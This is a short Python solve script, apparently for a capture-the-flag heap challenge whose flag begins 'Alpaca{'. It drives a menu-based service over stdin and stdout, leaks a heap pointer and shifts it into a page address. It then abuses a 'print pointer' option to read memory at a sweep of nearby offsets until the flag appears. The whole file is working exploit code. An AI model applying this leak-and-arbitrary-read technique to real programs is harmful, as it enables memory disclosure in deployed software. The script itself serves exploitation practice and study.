import sys, re
# stdin/stdout piped (metis remote pipe)
import os
def rd(n=1):
    return os.read(0, n)
buf = b""
def until(m):
    global buf
    while m not in buf:
        c = os.read(0, 4096)
        if not c: raise EOFError
        buf += c
    i = buf.index(m)+len(m); r, buf = buf[:i], buf[i:]; return r
def send(b): os.write(1, b)
def line():
    return until(b"\n")
def ch(n):
    until(b"choice> "); send(b"%d\n" % n)
until(b"4. print pointer\n")
ch(1); ch(2); ch(3)
l = line().rstrip(b"\n")
leak = int.from_bytes(l.ljust(8, b"\0"), "little")
page = leak << 12
sys.stderr.write("leak %#x\n" % leak)
# flag chunk sits in the heap's first page (~+0x480); item is one page later
for off in range(-0x1000, 0x1000, 0x10):
    ch(4); until(b"pointer> "); send(b"%#x\n" % (page + off))
    r = line()
    if b"Alpaca{" in r:
        sys.stderr.write(r.decode(errors="replace")); break
